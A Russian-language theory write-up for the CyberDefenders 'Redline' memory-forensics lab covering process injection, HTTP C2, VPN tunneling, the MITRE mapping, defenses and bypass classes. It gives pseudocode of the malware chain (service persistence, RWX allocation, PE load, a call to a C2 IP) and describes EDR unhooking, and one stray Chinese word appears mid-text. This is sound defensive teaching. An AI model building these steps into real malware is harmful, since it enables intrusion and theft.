# Redline Lab: теория

## What is it

**Memory forensics** — это класс задач, где артефакты атаки живут только в оперативной памяти: инъектированный код, распакованные пейлоады, ключи шифрования, сетевые сокеты. Malware сознательно не пишет себя на диск (fileless) или удаляет следы после запуска, поэтому традиционный disk-forensics бессилен. Анализ дампа памяти (через Volatility, Rekall, LiME) позволяет восстановить состояние системы в момент снятия дампа: какие процессы были, какие регионы памяти они выделили, с кем держали сетевые соединения.

В этой лабе мы имеем дело с **process injection + C2 over HTTP + protocol tunneling**: malware выделяет RWX-регион, загружает туда PE-пейлоад, общается с C2 по открытому HTTP и маскирует трафик через легитимный VPN.

## How it works

Условия, при которых атака возможна, формулируются через «чему доверяет система»:

1. **SCM доверяет зарегистрированным службам.** Malware регистрирует себя как сервис → получает родителя `svchost.exe` → проходит по whitelist'ам поведенческих средств.
2. **Диспетчер виртуальной памяти разрешает RWX.** Вызов `NtAllocateVirtualMemory(..., PAGE_EXECUTE_READWRITE)` успешен для любого процесса с достаточными правами. Без HVCI/VBS это легальный syscall.
3. **Сетевой стек не инспектирует HTTP-трафик на 80-м порту глубоко.** C2-запрос `GET /store/games/index.php` выглядит как обычный веб-серфинг.
4. **Пользовательские VPN не блокируются.** Outline создаёт TUN-интерфейс, весь трафик уходит через него — корпоративный IDS видит только зашифрованный туннель до шлюза Outline.

Пример уязвимой последовательности (псевдокод malware):

```c
// 1. Распаковка в Temp
WriteFile("%TEMP%\\c3912af058\\oneetx.exe", payload);

// 2. Регистрация службы для персистентности
CreateService("MalService", "C:\\Users\\...\\Temp\\c3912af058\\oneetx.exe");
StartService("MalService");  // родитель = svchost.exe

// 3. Выделение RWX-региона и загрузка PE
void* base = VirtualAlloc(NULL, 0x38000, MEM_COMMIT|MEM_RESERVE,
                          PAGE_EXECUTE_READWRITE);
memcpy(base, pe_payload, pe_size);  // MZ-заголовок в RWX

// 4. C2 через HTTP
InternetOpenUrl("http://77.91.124.20/store/games/index.php");
```

## Impact

- **Полный компромат хоста.** RWX-регион с MZ-пейлоадом = произвольный код в контексте процесса. Если процесс запущен от имени пользователя — кража credentials, ключей, сессий. Если через сервис — SYSTEM-права.
- **Персистентность через службу.** Переживает перезагрузку, сложно удаляется без отключения сервиса.
- **C2-канал.** Через `index.php` атакующий может: принимать exfiltrated data, загружать дополнительные модули (cobalt strike beacon, ransomware), отдавать команды lateral movement.
- **Обход сетевого мониторинга через Outline.** IDS/IPS не видит содержимое C2-трафика — только факт VPN-соединения.
- **Цепочка с другими техниками:** T1055 (Process Injection) → T1071.001 (C2 over HTTP) → T1572 (Protocol Tunneling) → T1078 (Valid Accounts, если украдены credentials) → T1021 (Remote Services, lateral movement).

## Defenses

1. **HVCI + VBS (первая линия).** Аппаратная защита: даже если malware получил RWX-регион, HVCI проверяет подпись каждой страницы перед исполнением. Неподписанный MZ-пейлоад не запустится — `STATUS_INVALID_IMAGE_HASH`. Работает на уровне hypervisor, malware не может это отключить из ring-3.
2. **WDAC в enforce-режиме (вторая линия).** Запрещает запуск бинарников из пользовательских путей (`AppData`, `Temp`) независимо от родителя. Менее надёжна, чем HVCI, потому что обходится через script-based атаки (PowerShell, mshta, wscript) — но в данном кейсе malware использует `.exe`, так что WDAC сработает.
3. **EDR memory scanning (третья линия).** CrowdStrike/SentinelOne/Defender сканируют VAD-регионы в runtime, ищут RWX + MZ / shellcode-сигнатуры. Менее надёжна, потому что malware может использовать direct syscalls + unhooking, чтобы спрятаться от EDR-хуков в `ntdll.dll`.
4. **Сетевые меры по умолчанию.** Windows Firewall с outbound-правилами, SmartScreen для неизвестных IP, Defender Network Protection блокирует соединение с known-bad IP из threat-intel.

## Why defenses break

Классы bypass'ов, которые использует malware этого типа:

- **Bypass 1: RWX без HVCI.** Если на хосте не включён VBS/HVCI (по умолчанию выключен на многих рабочих станциях), `PAGE_EXECUTE_READWRITE` работает штатно. Malware этим пользуется — выделяет RWX, грузит пейлоад, исполняет. Обход: включить HVCI.
- **Bypass 2: Living-off-the-land через rundll32.** Запуск DLL через `rundll32.exe` — легитимный бинарник Microsoft, подписанный, в whitelist'е AppLocker. Malware грузит свой код как DLL, а не как `.exe` — обходит правила запуска бинарников. Обход: WDAC с rule для `rundll32` (запрет загрузки DLL из пользовательских путей).
- **Bypass 3: C2 over HTTP вместо HTTPS.** Многие сетевые средства глубже инспектируют HTTPS (через TLS interception), но HTTP на 80-м порту часто пропускают как «legacy traffic». Malware сознательно использует HTTP, чтобы не триггерить TLS-аномалии. Обход: запрет outbound HTTP, только HTTPS через прокси с инспекцией.
- **Bypass 4: Protocol tunneling через Outline.** VPN шифрует весь трафик до своего шлюза — корпоративный IDS видит только UDP-поток до сервера Outline. C2-трафик внутри туннеля невидим. Обход: запрет пользовательских VPN на уровне NAC/MDM, либо强制 split-tunnel с инспекцией.
- **Bypass 5: Unhooking EDR.** Malware может перезаписать хуки EDR в `ntdll.dll` (техника Hell's Gate / Halo's Gate), чтобы `NtAllocateVirtualMemory` с RWX не триггерил алерт. Обход: EDR с kernel-callback (ObRegisterCallbacks, PsSetCreateProcessNotifyRoutine) — их нельзя unhook'нуть из ring-3.

## References

- [Volatility 3 Documentation](https://volatility3.readthedocs.io/en/latest/)
- [Microsoft: Virtualization-Based Security (VBS) and HVCI](https://learn.microsoft.com/en-us/windows-hardware/design/device-experiences/oem-vbs)
- [Microsoft: Windows Defender Application Control (WDAC)](https://learn.microsoft.com/en-us/windows/security/threat-protection/windows-defender-application-control/wdac)
- [MITRE ATT&CK — T1055 Process Injection](https://attack.mitre.org/techniques/T1055/)
- [MITRE ATT&CK — T1218.011 System Binary Proxy Execution: Rundll32](https://attack.mitre.org/techniques/T1218/011/)
- [MITRE ATT&CK — T1071.001 Application Layer Protocol: Web Protocols](https://attack.mitre.org/techniques/T1071/001/)
- [MITRE ATT&CK — T1572 Protocol Tunneling](https://attack.mitre.org/techniques/T1572/)
- [Hell's Gate: Direct Syscalls & Unhooking](https://github.com/am0nsec/HellsGate)
- [CyberDefenders — Redline Lab](https://cyberdefenders.org/blueteam-ctf-challenges/redline/)
